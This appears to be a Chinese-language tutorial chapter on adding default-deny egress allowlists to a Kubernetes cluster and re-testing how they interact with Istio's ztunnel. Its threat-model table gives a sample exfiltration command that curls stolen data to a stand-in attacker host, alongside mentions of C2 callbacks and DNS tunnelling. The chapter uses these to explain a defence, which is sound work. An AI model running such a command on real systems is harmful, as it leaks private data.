# Day 23 - 出站空白收口：Egress 白名单与 ztunnel 的第二次对质

## 从 Day 22 的挂账说起

Day 22 测试指南的路线图（04 篇 §七）把第一笔账记给了今天：

> **Egress 白名单**（Day 18 挂账 + 本日 Limitations 复测的前提）：CNP egress
> 规则 + `reserved:world` 控制，和 ztunnel 的交互是现成的实验题

三笔账在今天交汇：

```
Day 18 红线：  "本日只做 Ingress 方向（谁能连我）。Egress 白名单（禁 Pod
               直连外网）是另一个维度，留作后续。"
               → default-deny.yaml 从第一天起 policyTypes 就只有 [Ingress]

Day 22 挂账①： 官方说 ztunnel 注册后 "L4 策略失效"，本集群没复现——
               当时的解释猜想是"策略清一色 Ingress + 单节点"，
               而 Egress 正是文档点名的失效场景之一
               → 不做出站，这个"文档 vs 实测"矛盾永远没法判决

矩阵的短板：   入站 19 条白名单 + 三段 L7 全部建好，出站方向
               零条规则——半张安全矩阵
```

## 一、为什么"出站"单独是一件事

回看威胁模型的前提（Day 18 起就是"假设已被攻陷一层"）：假设
`order-service` 被打穿，攻击者拿到容器 shell，他能做什么？

```
❌ Day 18/22 的矩阵拦得住的：
   kratos → order:8080 乱打          ← Ingress 白名单：timeout
   order  → book 乱调 RPC            ← L7 gRPC：PERMISSION_DENIED
   扫描器 → 各服务端口                ← default-deny-ingress

✅ Day 23 之前矩阵完全不管的（policyTypes 没有 Egress = 出站无策略）：
   order ──HTTPS──▶ attacker.com:443  ← orders 表数据直接 POST 出去
   order ──任意──▶ 集群里任何没做 deny 的目标（monitoring、别的 ns）
   order ──DNS──▶ 任意域名            ← 隧道/信道回连
```

关键在于**包是有方向的**：数据外泄的包从 Pod 出去，Ingress 策略在它的
路径上根本不出现。门锁得再死，里面的人把东西从窗户递出去，门锁管不着。

出站要防的三类威胁（也是防火墙从来都是双向规则的原因）：

| 威胁 | Day 23 之前（出站全通） | Day 23 之后（default-deny-egress） |
|---|---|---|
| **数据外泄 exfiltration** | `curl -d @stolen https://attacker.io` 直接通 | 白名单外目标一律 timeout（实测：外网域名、裸 IP 双断） |
| **信道回连 C2** | 僵尸连控制服务器，任意方向 | 同上 |
| **横向移动** | 打集群里任何没做 deny 的目标 | 源侧白名单先砍一刀（双向判决的另一半） |

还有第二个理由：Egress 白名单是**配置漂移探测器**——webhook 指错外网
域名、依赖库 phone-home、镜像里混了东西，在"出站全通"的环境里全是
静默的，有了白名单会立刻超时暴露。和 Day 22 的"403 ≠ 404 就是漂移
信号"是同一个思路。

## 二、双向判决：两条独立的账

K8s NetworkPolicy 的方向语义：一条连接要**源的 egress ∧ 目的的
ingress** 同时放行才通。Day 23 之前只有后半张，所以同一对流量的
"拒绝"其实有两种完全不同的成因：

```
Day 23 之前：  kratos ──?──▶ order
                 ingress 有判决（default-deny-ingress + 白名单）
                 egress  无判决（policyTypes 没有 Egress）

Day 23 之后：  kratos ──?──▶ order
                 ingress 判：不在白名单 ❌
                 egress  判：不在白名单 ❌     ← 两侧都拒，链路更硬
```

推论一：**入站矩阵里的每一对白名单，出站侧都要有镜像**，否则双向
判决会把本来该通的业务链掐断——这就是今天 8 条 `allow-egress` 的
由来（矩阵逐对镜像，Day 18/22 原则）。

推论二：**反向测试的语义变了**。`kratos → order` 这个用例从"入站
判决"变成"双侧判决"——"链路被拒"的结论不变，但想**单独**看出站
判决，需要一个入站侧必然放行的目的地：

```
book ──▶ grafana.monitoring:3000
          monitoring ns 没有任何 NetworkPolicy → 入站侧全绿
          book 的 egress 白名单不含 grafana   → 只剩出站一个判决者
          实测超时 = 纯 EGRESS DENIED（Hubble 现场实录见 04 篇）
```

这是入站矩阵永远给不了的隔离验证，也是今天测试段的标志性用例。

## 三、四层模型对照（本仓库的进度条）

| 层 | 标准实践 | Day 22 之后 | Day 23 之后 |
|---|---|---|---|
| L3/L4 准入（入站） | default-deny + 依赖矩阵 | ✅ 18 NP + 4 CNP | ✅ 不变 |
| **L3/L4 准入（出站）** | default-deny-egress + 白名单 | ❌ **零规则** | ✅ **1+8 NP**（存储零出站） |
| 传输层认证+加密 | mesh mTLS / SPIFFE | ✅ ztunnel（Beta） | ✅ 不变，**Egress 方向复测完成** |
| L7 授权 | AuthorizationPolicy / rules.http | ✅ 三段规则 | ✅ 不变（判决仍在接收端） |
| 用户身份传播 | 网关签 JWT，下游验签 | ✅ Day 13/21 | ✅ 不变 |

## 四、Day 23 要回答的三个问题

1. **出站长什么样？** → 02 篇：按"发起端"聚合的 8 条白名单 + 一条
   DNS 共享条 + 存储零出站的硬声明
2. **ztunnel 注册后，Egress 判决还生效吗？**（官方 Limitations 的
   Egress 场景，Day 22 没有出站策略可测）→ 04 篇给出注册前后的
   对照实测——结论与 Day 22 一致：**没有复现**，外加一条方法论
   caveat 如实记录
3. **怎么观察出站判决？** → Hubble `EGRESS DENIED` 现场 + 指标，
   04 篇观测段兑现

范围红线（本日明确不做）：**零 Gateway API 改动**——本仓库 Day 17 起
只装 standard channel CRD，experimental 字段在 schema 层就过不了；
出站白名单和网关是两个正交的面，不混在一天里（见 02 篇 §五）。

下一步：出站矩阵的具体设计与 ztunnel 复测方案（02 篇）。
